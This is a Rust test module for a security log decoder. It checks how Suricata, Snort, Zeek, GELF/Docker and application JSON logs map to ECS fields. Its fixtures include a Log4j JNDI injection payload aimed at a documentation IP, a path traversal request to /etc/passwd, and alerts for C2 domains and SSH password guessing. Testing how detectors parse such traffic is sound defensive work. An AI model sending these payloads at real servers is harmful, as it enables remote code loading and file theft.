        let zeek = line(
            r#"{"ts":1798801199.25,"uid":"CHhAvVGS1DHFjwGM9","id.orig_h":"fe80:0:0::1","id.orig_p":5,"id.resp_h":"192.0.2.1","id.resp_p":53,"proto":"udp","query":"evil.example"}"#,
        );
        is(
            &zeek,
            ZEEK,
            "zeek fe80::1 to 192.0.2.1 port 53 udp evil.example",
            &[("uid", "CHhAvVGS1DHFjwGM9"), (ecs::SOURCE_IP, "fe80::1")],
        );
        assert_eq!(zeek.field(ecs::USER_ID), None);
    }

    /// As version 7.0.3 of Suricata wrote it of packets made for it.
    #[test]
    fn what_suricata_saw() {
        let blocked = line(
            r#"{"timestamp":"2027-01-01T10:59:59.039999+0000","flow_id":2013273295445181,"pcap_cnt":4,"event_type":"alert","src_ip":"203.0.113.7","src_port":51234,"dest_ip":"192.0.2.1","dest_port":80,"proto":"TCP","pkt_src":"wire/pcap","tx_id":0,"alert":{"action":"blocked","gid":1,"signature_id":2034567,"rev":2,"signature":"ET EXPLOIT [Example] Log4j jndi, in the URI","category":"Attempted Administrator Privilege Gain","severity":1,"metadata":{"affected_product":["Any"],"attack_target":["Server"],"cve":["CVE_2021_44228"],"mitre_tactic_id":["TA0001"],"mitre_technique_id":["T1190"],"signature_severity":["Critical"]}},"http":{"hostname":"shop.example","url":"/?x=${jndi:ldap://203.0.113.9/a}","http_user_agent":"curl/8","http_method":"GET","protocol":"HTTP/1.1","length":0},"app_proto":"http","direction":"to_server","flow":{"pkts_toserver":3,"pkts_toclient":1,"bytes_toserver":251,"bytes_toclient":54,"start":"2027-01-01T10:59:59.009999+0000","src_ip":"203.0.113.7","dest_ip":"192.0.2.1","src_port":51234,"dest_port":80}}"#,
        );
        is(
            &blocked,
            SURICATA,
            "ET EXPLOIT [Example] Log4j jndi, in the URI",
            &[
                (ecs::EVENT_CATEGORY, "intrusion_detection"),
                (ecs::EVENT_TYPE, "denied"),
                (ecs::RULE_ID, "2034567"),
                (ecs::RULE_CATEGORY, "Attempted Administrator Privilege Gain"),
                (ecs::SOURCE_IP, "203.0.113.7"),
                (ecs::URL_DOMAIN, "shop.example"),
                (ecs::URL_QUERY, "x=${jndi:ldap://203.0.113.9/a}"),
                ("alert.metadata.mitre_technique_id", "T1190"),
            ],
        );
        let asked = line(
            r#"{"timestamp":"2027-01-01T10:59:59.209999+0000","flow_id":2027840839607384,"pcap_cnt":21,"event_type":"alert","src_ip":"10.0.0.5","src_port":40000,"dest_ip":"192.0.2.53","dest_port":53,"proto":"UDP","pkt_src":"wire/pcap","tx_id":0,"alert":{"action":"allowed","gid":1,"signature_id":2034568,"rev":1,"signature":"ET MALWARE Observed DNS Query to C2 Domain (evil .example)","category":"Domain Observed Used for C2 Detected","severity":1,"metadata":{"signature_severity":["Major"]}},"dns":{"query":[{"type":"query","id":7,"rrname":"evil.example","rrtype":"A","tx_id":0,"opcode":0}]},"app_proto":"dns","direction":"to_server","flow":{"pkts_toserver":1,"pkts_toclient":0,"bytes_toserver":72,"bytes_toclient":0,"start":"2027-01-01T10:59:59.209999+0000","src_ip":"10.0.0.5","dest_ip":"192.0.2.53","src_port":40000,"dest_port":53}}"#,
        );
        is(
            &asked,
            SURICATA,
            "ET MALWARE Observed DNS Query to C2 Domain (evil .example)",
            &[
                (ecs::EVENT_TYPE, "allowed"),
                (ecs::RULE_CATEGORY, "Domain Observed Used for C2 Detected"),
                (ecs::DNS_QUESTION, "evil.example"),
                (ecs::SOURCE_IP, "10.0.0.5"),
            ],
        );
        // Version 8 has another list, and says what became of the packet.
        let e = line(
            r#"{"event_type":"alert","src_ip":"10.0.0.5","alert":{"action":"allowed","gid":1,"signature":"x","severity":4},"verdict":{"action":"drop"},"dns":{"version":3,"queries":[{"rrname":"a.example","rrtype":"A"}]},"tls":{"sni":"b.example"}}"#,
        );
        let want = [
            (ecs::EVENT_TYPE, "denied"),
            (ecs::DNS_QUESTION, "a.example"),
            (ecs::DESTINATION_DOMAIN, "b.example"),
        ];
        is(&e, SURICATA, "x", &want);
        assert_eq!(e.severity(), Severity::Info);
        let e = line(
            r#"{"flow_id":1,"event_type":"drop","src_ip":"203.0.113.7","drop":{"len":60,"reason":"rules"}}"#,
        );
        let want = [
            (ecs::EVENT_CATEGORY, "network"),
            (ecs::EVENT_TYPE, "denied"),
        ];
        assert_eq!(want.map(|(n, _)| e.field(n)), want.map(|(_, v)| Some(v)));
        let e = line(r#"{"flow_id":1,"event_type":"flow","src_ip":"203.0.113.7"}"#);
        assert_eq!(e.field(ecs::EVENT_CATEGORY), None);
        // Any program may call what happened that.
        let e = line(r#"{"event_type":"alert","msg":"m"}"#);
        is(&e, FILE, "m", &[("event_type", "alert")]);
        // A name server of its own may write one name.
        let e = line(r#"{"dns.query":"c.example","msg":"m"}"#);
        is(&e, FILE, "m", &[(ecs::DNS_QUESTION, "c.example")]);
        for odd in ["[]", r#"[{"rrname":""}]"#, r#"[{"rrname":"a\"b"}]"#] {
            let e = line(&format!(r#"{{"dns":{{"query":{odd}}},"msg":"m"}}"#));
            assert_eq!(e.field(ecs::DNS_QUESTION), None, "{odd}");
        }
    }

    /// In the members it writes unless told otherwise, and in those it can.
    #[test]
    fn what_version_3_of_snort_saw() {
        let few = line(
            r#"{ "timestamp" : "06/25-00:26:20.486018", "pkt_num" : 1, "proto" : "UDP", "pkt_gen" : "raw", "pkt_len" : 41, "dir" : "C2S", "src_ap" : "127.0.0.1:36965", "dst_ap" : "127.0.0.1:31337", "rule" : "1:1000001:1", "class" : "none", "action" : "would_drop" }"#,
        );
        is(
            &few,
            SNORT,
            "would_drop",
            &[
                (ecs::RULE_ID, "1000001"),
                (ecs::EVENT_CATEGORY, "intrusion_detection"),
                (ecs::EVENT_TYPE, "allowed"),
                (ecs::NETWORK_TRANSPORT, "udp"),
                (ecs::SOURCE_IP, "127.0.0.1"),
                (ecs::SOURCE_PORT, "36965"),
                (ecs::DESTINATION_IP, "127.0.0.1"),
                (ecs::DESTINATION_PORT, "31337"),
            ],
        );
        assert_eq!(few.severity(), Severity::Info);
        for name in [ecs::RULE_NAME, ecs::RULE_CATEGORY] {
            assert_eq!(few.field(name), None, "{name}");
        }
        let all = line(
            r#"{ "pkt_num" : 1, "src_addr" : "203.0.113.7", "src_port" : 51234, "dst_addr" : "192.0.2.1", "dst_port" : 80, "gid" : 1, "sid" : 58722, "rev" : 6, "msg" : "SERVER-OTHER Apache Log4j attempt", "class" : "Attempted User Privilege Gain", "priority" : 1, "action" : "drop" }"#,
        );
        is(
            &all,
            SNORT,
            "SERVER-OTHER Apache Log4j attempt",
            &[
                (ecs::RULE_ID, "58722"),
                (ecs::RULE_NAME, "SERVER-OTHER Apache Log4j attempt"),
                (ecs::RULE_CATEGORY, "Attempted User Privilege Gain"),
                (ecs::EVENT_TYPE, "denied"),
                (ecs::SOURCE_IP, "203.0.113.7"),
                (ecs::DESTINATION_IP, "192.0.2.1"),
            ],
        );
        assert_eq!(all.severity(), Severity::High);
        let e = line(r#"{"sid":4,"gid":5,"class":"x","msg":"a program of its own"}"#);
        assert_eq!((e.source(), e.field(ecs::RULE_ID)), (FILE, None));
    }

    #[test]
    fn what_a_program_writes_about_itself() {
        for (text, source, message, severity) in [
            (
                r#"{"level":50,"time":1798801199000,"pid":12,"hostname":"api-1","msg":"no such user"}"#,
                FILE,
                "no such user",
                Severity::High,
            ),
            (
                r#"{"@t":"2027-01-01T10:59:59Z","@m":"Denied","@l":"Warning","Application":"Shop"}"#,
                "Shop",
                "Denied",
                Severity::Medium,
            ),
            (
                r#"{"@timestamp":"2027-01-01T10:59:59Z","log.level":"FATAL","message":"gone","service.name":"pay"}"#,
                "pay",
                "gone",
                Severity::Critical,
            ),
            (
                r#"@cee: {"msg":"kept","severity":"notice","program":"wardeon.hub"}"#,
                source::FORGED,
                "kept",
                Severity::Low,
            ),
        ] {
            let e = line(text);
            is(&e, source, message, &[(ecs::HOST_NAME, "web-1")]);
            assert_eq!(e.severity(), severity, "{text}");
        }
        let node = line(
            r#"{"level":30,"time":1798801199000,"pid":12,"uid":33,"hostname":"api-1","msg":"up"}"#,
        );
        is(
            &node,
            FILE,
            "up",
            &[
                (ecs::PROCESS_PID, "12"),
                (ecs::USER_ID, "33"),
                // A line may say any host. It is the one it was read on.
                (ecs::OBSERVER_NAME, "api-1"),
                ("level", "30"),
            ],
        );
        assert_eq!(node.time_unix_nanos(), 1_798_801_199_000_000_000);
    }

    #[test]
    fn a_line_in_an_object_is_read_as_one() {
        // As Docker keeps what containers write, and journald exports it.
        let sshd = line(
            r#"{"log":"Jan  1 10:59:59 box sshd[7]: Failed password for root from 203.0.113.7 port 22 ssh2\n","stream":"stderr","time":"2027-01-01T10:59:59.5Z"}"#,
        );
        is(
            &sshd,
            "sshd",
            "Jan  1 10:59:59 box sshd[7]: Failed password for root from 203.0.113.7 port 22 ssh2\n",
            &[
                (ecs::SOURCE_IP, "203.0.113.7"),
                (ecs::USER_NAME, "root"),
                ("stream", "stderr"),
            ],
        );
        let journal = line(
            r#"{"SYSLOG_IDENTIFIER":"sshd","_PID":"7","_HOSTNAME":"box","PRIORITY":"6","MESSAGE":"Failed password for root from 203.0.113.7 port 22 ssh2"}"#,
        );
        is(
            &journal,
            "sshd",
            "Failed password for root from 203.0.113.7 port 22 ssh2",
            &[(ecs::SOURCE_IP, "203.0.113.7"), (ecs::PROCESS_PID, "7")],
        );
        let twice = line(
            r#"{"log":"{\"msg\":\"in\",\"level\":\"error\",\"user\":\"ann\"}\n","stream":"stdout"}"#,
        );
        is(
            &twice,
            FILE,
            "in",
            &[(ecs::USER_NAME, "ann"), ("stream", "stdout")],
        );
        assert_eq!(twice.severity(), Severity::High);
        let web = line(
            r#"{"log":"203.0.113.7 - - [01/Jan/2027:10:59:59 +0000] \"GET /x?a=1 HTTP/1.1\" 404 5 \"-\" \"curl\"\n","stream":"stdout"}"#,
        );
        assert_eq!(web.source(), WEB_ACCESS);
        assert_eq!(web.field(ecs::URL_PATH), Some("/x"));
        // In Kubernetes the line says which container wrote it, by a name
        // that may be anything.
        let pod = line(
            r#"{"log":"203.0.113.7 - - [01/Jan/2027:10:59:59 +0000] \"GET /x?a=1 HTTP/1.1\" 404 5 \"-\" \"curl\"","kubernetes":{"container_name":"front"}}"#,
        );
        assert_eq!(pod.source(), WEB_ACCESS);
        for (name, value) in [
            (ecs::SOURCE_IP, "203.0.113.7"),
            (ecs::URL_PATH, "/x"),
            (ecs::SERVICE_NAME, "front"),
        ] {
            assert_eq!(pod.field(name), Some(value));
        }
        // No end to it.
        let mut text = String::from("x");
        for _ in 0..9 {
            text = format!("{{\"log\":{text:?}}}");
        }
        assert!(line(&text).message().starts_with('{'));
    }

    /// Whoever sends a request chooses what is in it, another address
    /// included, and that must not stand for the one the request was for.
    #[test]
    fn an_address_in_a_request_does_not_hide_what_was_asked_for() {
        let of = |url: &str| {
            let e = line(&format!(
                r#"{{"method":"GET","status":200,"host":"shop.example","uri":"{url}"}}"#
            ));
            [ecs::URL_DOMAIN, ecs::URL_PATH, ecs::URL_QUERY]
                .map(|n| e.field(n).unwrap_or("").to_owned())
        };
        for (url, want) in [
            (
                "/a/../../etc/passwd?x=http://a.example/b",
                [
                    "shop.example",
                    "/a/../../etc/passwd",
                    "x=http://a.example/b",
                ],
            ),
            (
                "/?x=${jndi:ldap://203.0.113.9/a}",
                ["shop.example", "/", "x=${jndi:ldap://203.0.113.9/a}"],
            ),
            (
                "/go/http://a.example/b",
                ["shop.example", "/go/http://a.example/b", ""],
            ),
            ("://a.example/b", ["shop.example", "://a.example/b", ""]),
            (
                "https://b.example?x=http://a.example/b",
                ["b.example", "/", "x=http://a.example/b"],
            ),
        ] {
            assert_eq!(of(url), want, "{url}");
        }
    }

    #[test]
    fn over_syslog() {
        let mut e = Event::new(1_798_801_200_000_000_000, source::SYSLOG, Limits::DEFAULT);
        e.set_message(
            r#"<14>1 2027-01-01T10:59:59Z fw app 9 - - {"msg":"x","time":"2020-01-01T00:00:00Z","user":"ann"}"#,
        );
        decode(&mut e, &mut Spare::default());
        is(
            &e,
            "app",
            "x",
            &[
                (ecs::HOST_NAME, "fw"),
                (ecs::PROCESS_PID, "9"),
                (ecs::USER_NAME, "ann"),
            ],
        );
        // That clock is wrong.
        assert_eq!(e.time_unix_nanos(), 1_798_801_200_000_000_000);
    }

    /// What Docker sends of a container, of which `text` is the line.
    fn docker(text: &str) -> String {
        format!(
            r#"{{"version":"1.1","host":"docker-1","short_message":{text:?},"timestamp":1798801199.25,"level":3,"_command":"nginx -g","_container_id":"5b6e","_container_name":"shop","_image_name":"nginx:1","_tag":"5b6e","_version":"7","_hostname":"inside"}}"#
        )
    }

    const CAME: i64 = 1_798_801_200_000_000_000;

    /// Of a device that is called `name`, or of one that passes on what
    /// others say.
    fn network(name: Option<&str>) -> Event {
        let mut e = Event::new(CAME, source::SYSLOG, Limits::DEFAULT);
        if let Some(n) = name {
            e.push_field(ecs::HOST_NAME, n);
        }
        e
    }

    #[test]
    fn gelf_from_the_network_is_of_the_host_it_says_only_if_that_may_say_so() {
        let mut spare = Spare::default();
        for (name, host, own) in [
            (Some("fw-1"), "fw-1", "docker-1"),
            (None, "docker-1", "inside"),
        ] {
            let mut e = network(name);
            e.set_message(&docker("started"));
            decode(&mut e, &mut spare);
            is(
                &e,
                "shop",
                "started",
                &[
                    (ecs::HOST_NAME, host),
                    (ecs::CONTAINER_NAME, "shop"),
                    ("image_name", "nginx:1"),
                    // Its own, and not the one of the format.
                    ("version", "7"),
                ],
            );
            assert_eq!(e.severity(), Severity::High);
            assert_eq!(e.time_unix_nanos(), CAME - 750_000_000);
            let hosts: Vec<_> = e.fields().filter(|(n, _)| *n == "observer.name").collect();
            assert!(
                hosts.iter().any(|(_, v)| *v == own || *v == "inside"),
                "{hosts:?}"
            );
        }
        // Nobody says whose it is who only writes `host` into what they log,
        // nor what a program wrote that is inside.
        for text in [
            r#"{"host":"db-1","msg":"x","version":"1.1"}"#.to_owned(),
            r#"{"host":"db-1","short_message":"x"}"#.to_owned(),
            r#"{"host":"db-1","headers":{"short_message":"x","version":"1.1"}}"#.to_owned(),
            r#"{"host":"db-1","version":"1.1","_short_message":"x"}"#.to_owned(),
            format!(r#"{{"log":{:?}}}"#, docker("x")),
        ] {
            let mut e = network(None);
            e.set_message(&text);
            decode(&mut e, &mut spare);
            assert_eq!(e.field(ecs::HOST_NAME), None, "{text}");
            assert!(e.field(ecs::OBSERVER_NAME).is_some(), "{text}");
        }
        let mut e = network(None);
        e.set_message(r#"{"msg":"x","version":"1.1"}"#);
        decode(&mut e, &mut spare);
        is(&e, JSON, "x", &[("version", "1.1")]);
        // A program's own version may read as one of the format. And a host
        // is one that sent it, if it tells of a request too.
        let mut e = network(None);
        e.set_message(
            r#"{"version":"1.1","host":"box","short_message":"x","_version":"1.0","_method":"GET","_status":200,"_path":"/a"}"#,
        );
        decode(&mut e, &mut spare);
        let want = [("version", "1.0"), (ecs::HOST_NAME, "box")];
        is(&e, WEB_ACCESS, "x", &want);
        assert_eq!(e.field(ecs::URL_DOMAIN), None);
        let mut e = network(Some("fw-1"));
        e.set_message(
            r#"{"version":"1.1","host":"box","short_message":"x","_method":"GET","_status":200}"#,
        );
        decode(&mut e, &mut spare);
        is(&e, JSON, "x", &[(ecs::OBSERVER_NAME, "box")]);
        assert_eq!(e.field(ecs::URL_DOMAIN), None);
    }

    #[test]
    fn of_a_long_object_from_the_network_nothing_is_lost_but_the_end_of_its_message() {
        let mut spare = Spare::default();
        let long = "x".repeat(3 * Limits::DEFAULT.max_message_bytes);
        let read = |text: &str, spare: &mut Spare| {
            let mut e = network(Some("docker-1"));
            super::super::decode_long(&mut e, text, spare);
            decode(&mut e, spare);
            e
        };
        let e = read(&docker(&long), &mut spare);
        let kept = long.get(..Limits::DEFAULT.max_message_bytes).unwrap_or("");
        is(&e, "shop", kept, &[("image_name", "nginx:1")]);
        assert_eq!(e.time_unix_nanos(), CAME - 750_000_000);
        // A short one is the same as if it had come as a line.
        let e = read(&docker("started"), &mut spare);
        is(&e, "shop", "started", &[("image_name", "nginx:1")]);
        // A clock that is wrong.
        let e = read(r#"{"msg":"x","time":"2020-01-01T00:00:00Z"}"#, &mut spare);
        assert_eq!((e.time_unix_nanos(), e.message()), (CAME, "x"));
        // No whole object: what can be read of one, or a line.
        let text = format!(r#"{{"user":"ann","msg":"{long}"#);
        let e = read(&text, &mut spare);
        let kept = text.get(..Limits::DEFAULT.max_message_bytes).unwrap_or("");
        is(&e, JSON, kept, &[(ecs::USER_NAME, "ann")]);
        assert_eq!(e.field_count(), 2, "nothing twice: {e:?}");
        let text = format!(r#"{{"version":"1.1","host":"box","short_message":"x","_a":"{long}"#);
        let mut e = network(None);
        super::super::decode_long(&mut e, &text, &mut spare);
        decode(&mut e, &mut spare);
        let hosts = [ecs::HOST_NAME, ecs::OBSERVER_NAME].map(|n| e.field(n));
        assert_eq!(hosts, [Some("box"), None], "{e:?}");
        let text = format!(r#"{{"user":"ann"}} {long}"#);
        let e = read(&text, &mut spare);
        assert_eq!((e.field_count(), e.source()), (1, source::SYSLOG));
    }

    #[test]
    fn what_looks_like_an_object_does_not_hide_a_line() {
        // A web server that writes the host a client asked for first.
        for host in [r#"{"source.ip":"10.0.0.1"}"#, r#"{"a":""#, "{"] {
            let text = format!(
                r#"{host} 203.0.113.7 - - [01/Jan/2027:10:59:59 +0000] "GET /x HTTP/1.1" 404 5 "-" "curl""#
            );
            let e = line(&text);
            assert_eq!(e.message(), text);
            assert_eq!(
                e.field(ecs::SOURCE_IP).unwrap_or("203.0.113.7"),
                "203.0.113.7"
            );
            assert_eq!(e.field("a"), None);
        }
    }

    #[test]
    fn an_object_with_too_much_keeps_what_rules_need() {
        let mut text = String::from("{");
        for i in 0..200 {
            text.push_str(&format!("\"http_x_{i}\":\"{i}\","));
        }
        text.push_str(r#""msg":"m","src_ip":"203.0.113.7","user":"ann","method":"GET","uri":"/x?y","status":200,"user_agent":"z","http_host":"h"}"#);
        let e = line(&text);
        is(
            &e,
            WEB_ACCESS,
            &text,
            &[
                (ecs::SOURCE_IP, "203.0.113.7"),
                (ecs::USER_NAME, "ann"),
                (ecs::URL_PATH, "/x"),
                (ecs::URL_QUERY, "y"),
                (ecs::USER_AGENT, "z"),
                (ecs::URL_DOMAIN, "h"),
                ("http_x_0", "0"),
            ],
        );
        assert!(e.lost() > 0);
        // One that was cut keeps the whole line too.
        let cut = r#"{"msg":"m","src_ip":"203.0.113.7","text":"to be contin"#;
        let e = line(cut);
        is(&e, FILE, cut, &[(ecs::SOURCE_IP, "203.0.113.7")]);
    }

    #[test]
    fn which_host_it_is_from() {
        for (text, way, name, value) in [
            (
                r#"{"host":"db-1","msg":"x"}"#,
                Way::Sent,
                ecs::HOST_NAME,
                "db-1",
            ),
            (
                r#"{"host":"db-1","msg":"x"}"#,
                Way::Gelf,
                ecs::HOST_NAME,
                "db-1",
            ),
            (
                r#"{"host":"db-1","msg":"x"}"#,
                Way::Line,
                ecs::OBSERVER_NAME,
                "db-1",
            ),
            (
                r#"{"host":"shop.example","method":"GET","path":"/","status":200}"#,
                Way::Sent,
                ecs::URL_DOMAIN,
                "shop.example",
            ),
            (
                r#"{"host":"db-1","_method":"GET","_path":"/","_status":200}"#,
                Way::Gelf,
                ecs::HOST_NAME,
                "db-1",
            ),
            (
                r#"{"host":{"name":"db-1"}}"#,
                Way::Sent,
                ecs::HOST_NAME,
                "db-1",
            ),
        ] {
            let e = sent(text, way);
            assert_eq!(e.field(name), Some(value), "{text}");
            let hosts = [ecs::HOST_NAME, ecs::OBSERVER_NAME, ecs::URL_DOMAIN];
            let some = hosts.iter().filter(|n| e.field(n).is_some()).count();
            assert_eq!(some, 1, "{text}");
        }
    }

    #[test]
    fn of_several_addresses_the_one_a_client_cannot_choose() {
        for (text, ip, other) in [
            (
                r#"{"sourceIPs":["10.0.0.1","203.0.113.7"]}"#,
                Some("203.0.113.7"),
                None,
            ),
            (
                r#"{"remote_addr":"10.0.0.9","client_ip":"203.0.113.7"}"#,
                Some("203.0.113.7"),
                Some(("remote_ip", "10.0.0.9")),
            ),
            (
                r#"{"client_ip":"203.0.113.7","remote_addr":"10.0.0.9"}"#,
                Some("203.0.113.7"),
                Some(("remote_ip", "10.0.0.9")),
            ),
            (r#"{"src":"::ffff:203.0.113.7"}"#, Some("203.0.113.7"), None),
            (r#"{"src":"somewhere"}"#, None, Some(("src", "somewhere"))),
            (
                r#"{"source":"203.0.113.7"}"#,
                None,
                Some(("source", "203.0.113.7")),
            ),
        ] {
            let e = sent(text, Way::Sent);
            assert_eq!(e.field(ecs::SOURCE_IP), ip, "{text}");
            if let Some((name, value)) = other {
                assert_eq!(e.field(name), Some(value), "{text}");
            }
        }
    }

    #[test]
    fn times_in_every_unit() {
        const T: i64 = 1_798_801_199;
        for (text, want) in [
            ("1798801199", Some(T * 1_000_000_000)),
            ("1798801199.25", Some(T * 1_000_000_000 + 250_000_000)),
            ("1798801199250", Some(T * 1_000_000_000 + 250_000_000)),
            ("1798801199250.5", Some(T * 1_000_000_000 + 250_500_000)),
            ("1798801199250000", Some(T * 1_000_000_000 + 250_000_000)),
            ("1798801199250000001", Some(T * 1_000_000_000 + 250_000_001)),
            ("2027-01-01T10:59:59Z", Some(T * 1_000_000_000)),
            ("12", None),
            ("-1798801199", None),
            ("99999999999999999999", None),
            ("soon", None),
            ("", None),
        ] {
            assert_eq!(when(text), want, "{text}");
        }
    }

    /// Every name is looked up in small letters, and one over the limit
    /// would never be found.
    #[test]
    fn names_can_be_found() {
        let code = include_str!("json.rs");
        let (_, table) = code.split_once("match name {").unwrap_or_default();
        let (table, _) = table.split_once("_ => Own,").unwrap_or_default();
        let names: Vec<_> = table
            .lines()
            .filter(|l| !l.trim_start().starts_with("//"))
            .flat_map(|l| l.split("=>").take(1))
            .flat_map(|l| l.split('"').skip(1).step_by(2))
            .collect();
        assert!(names.len() > 150, "{}", names.len());
        for n in &names {
            assert!(n.len() <= MAX_KNOWN && *n == n.to_ascii_lowercase(), "{n}");
        }
    }

    /// A line of the file at `path`.
    fn of_file(path: &str, text: &str) -> Event {
        let mut e = Event::new(7, FILE, Limits::DEFAULT);
        e.set_message(text);
        e.push_field(ecs::HOST_NAME, "web-1");
        e.push_field("log.file.path", path);
        decode(&mut e, &mut Spare::default());
        e
    }

    #[test]
    fn zeek() {
        let conn = of_file(
            "/opt/zeek/logs/current/conn.log",
            r#"{"ts":1798801199.5,"uid":"CHhAvVGS1DHFjwGM9","id.orig_h":"10.0.0.5","id.orig_p":51234,"id.resp_h":"192.0.2.1","id.resp_p":443,"proto":"tcp","service":"ssl","duration":0.2,"orig_bytes":517,"resp_bytes":4096,"conn_state":"SF","local_orig":true,"missed_bytes":0,"history":"ShADadFf"}"#,
        );
        is(
            &conn,
            ZEEK,
            "conn 10.0.0.5 to 192.0.2.1 port 443 tcp ssl SF",
            &[
                (zeek::LOG, "zeek.conn"),
                (ecs::SOURCE_IP, "10.0.0.5"),
                (ecs::SOURCE_PORT, "51234"),
                (ecs::DESTINATION_IP, "192.0.2.1"),
                (ecs::DESTINATION_PORT, "443"),
                (ecs::NETWORK_TRANSPORT, "tcp"),
                (ecs::NETWORK_PROTOCOL, "ssl"),
                (ecs::SOURCE_BYTES, "517"),
                (ecs::DESTINATION_BYTES, "4096"),
                ("conn_state", "SF"),
                ("uid", "CHhAvVGS1DHFjwGM9"),
            ],
        );
        assert_eq!(conn.time_unix_nanos(), 1_798_801_199_500_000_000);
        assert_eq!(conn.field("service"), None);

        // As another program sends it on, in the order of the alphabet.
        let dns = line(
            r#"{"_path":"dns","_write_ts":"2027-01-01T10:59:59Z","answers":["192.0.2.9","192.0.2.10"],"id.orig_h":"10.0.0.5","id.orig_p":5353,"id.resp_h":"10.0.0.1","id.resp_p":53,"proto":"udp","qtype_name":"A","query":"bad.example","rcode_name":"NOERROR","ts":"2027-01-01T10:59:59Z"}"#,
        );
        is(
            &dns,
            ZEEK,
            "dns 10.0.0.5 to 10.0.0.1 port 53 bad.example A NOERROR",
            &[
                (zeek::LOG, "zeek.dns"),
                (ecs::DNS_QUESTION, "bad.example"),
                ("answers", "192.0.2.9, 192.0.2.10"),
            ],
        );
        assert_eq!(dns.field("query"), None);
        assert_eq!(dns.field("path"), None);

        // It is no log of a web server of ours, and the host in it is not
        // the one it is from.
        let http = of_file(
            "/opt/zeek/logs/current/http.log",
            r#"{"host":"shop.example","ts":1798801199.5,"uid":"C1","id.orig_h":"10.0.0.5","id.orig_p":51234,"id.resp_h":"192.0.2.1","id.resp_p":80,"trans_depth":1,"method":"GET","uri":"/a?b=c","user_agent":"curl/8","status_code":200}"#,
        );
        is(
            &http,
            ZEEK,
            "http 10.0.0.5 to 192.0.2.1 port 80 GET shop.example /a?b=c 200",
            &[
                (ecs::URL_DOMAIN, "shop.example"),
                (ecs::URL_PATH, "/a"),
                (ecs::HTTP_STATUS, "200"),
                (ecs::USER_AGENT, "curl/8"),
            ],
        );
        assert_eq!(http.field(ecs::OBSERVER_NAME), None);

        let smb = line(
            r#"{"_path":"smb_files","ts":1798801199.5,"uid":"C1","id.orig_h":"10.0.0.5","id.orig_p":1,"id.resp_h":"10.0.0.9","id.resp_p":445,"action":"SMB::FILE_OPEN","path":"\\\\10.0.0.9\\C$","name":"Temp\\a.exe","size":0}"#,
        );
        is(
            &smb,
            ZEEK,
            "smb_files 10.0.0.5 to 10.0.0.9 port 445 Temp\\a.exe",
            &[
                ("path", "\\\\10.0.0.9\\C$"),
                (ecs::FILE_NAME, "Temp\\a.exe"),
                (ecs::EVENT_ACTION, "SMB::FILE_OPEN"),
            ],
        );

        // One that somebody on the network calls itself is not our host.
        let dhcp = sent(
            r#"{"_path":"dhcp","ts":1798801199.5,"uids":["C1"],"client_addr":"10.0.0.7","mac":"00:00:5e:00:53:01","host_name":"db-1"}"#,
            Way::Sent,
        );
        assert_eq!(dhcp.field(ecs::HOST_NAME), None);
        assert_eq!(dhcp.field("host_name"), Some("db-1"));

        let notice = line(
            r#"{"_path":"notice","ts":1798801199.5,"note":"SSH::Password_Guessing","msg":"203.0.113.7 appears to be guessing SSH passwords (seen in 30 connections).","sub":"Sampled servers:  192.0.2.1","src":"203.0.113.7","peer_descr":"zeek","actions":["Notice::ACTION_LOG"]}"#,
        );
        is(
            &notice,
            ZEEK,
            "203.0.113.7 appears to be guessing SSH passwords (seen in 30 connections).",
            &[
                (ecs::RULE_NAME, "SSH::Password_Guessing"),
                (ecs::SOURCE_IP, "203.0.113.7"),
            ],
        );

        // Nothing but where it is says that this is Zeek's.
        let known = of_file(
            "/opt/zeek/logs/current/known_hosts.log",
            r#"{"ts":1798801199.5,"host":"10.0.0.5"}"#,
        );
        is(
            &known,
            ZEEK,
            "known_hosts 10.0.0.5",
            &[("host", "10.0.0.5")],
        );
    }

    #[test]
    fn what_only_looks_a_little_like_zeek_is_not() {
        let app = of_file(
            "/var/log/app/http.log",
            r#"{"ts":1798801199.5,"msg":"started","host":"box","service":"shop"}"#,
        );
        is(&app, "shop", "started", &[(ecs::OBSERVER_NAME, "box")]);
        assert_eq!(app.field(zeek::LOG), None);
        let gelf = line(
            r#"{"version":"1.1","host":"box","short_message":"hello","_path":"orders","_query":"q"}"#,
        );
        // What somebody wrote in a form of ours does not make it Zeek's.
        for form in [
            r#"{"ts":1798801199.5,"method":"GET","uri":"/","status":200,"note":"see std::vector, please"}"#,
            r#"{"time":1798801199.5,"method":"GET","uri":"/","status":200,"note":"A::B","id":{"orig_h":"10.0.0.1"}}"#,
        ] {
            let e = line(form);
            assert_eq!(e.source(), WEB_ACCESS, "{form}");
        }
        is(&gelf, FILE, "hello", &[("path", "orders"), ("query", "q")]);
    }
}
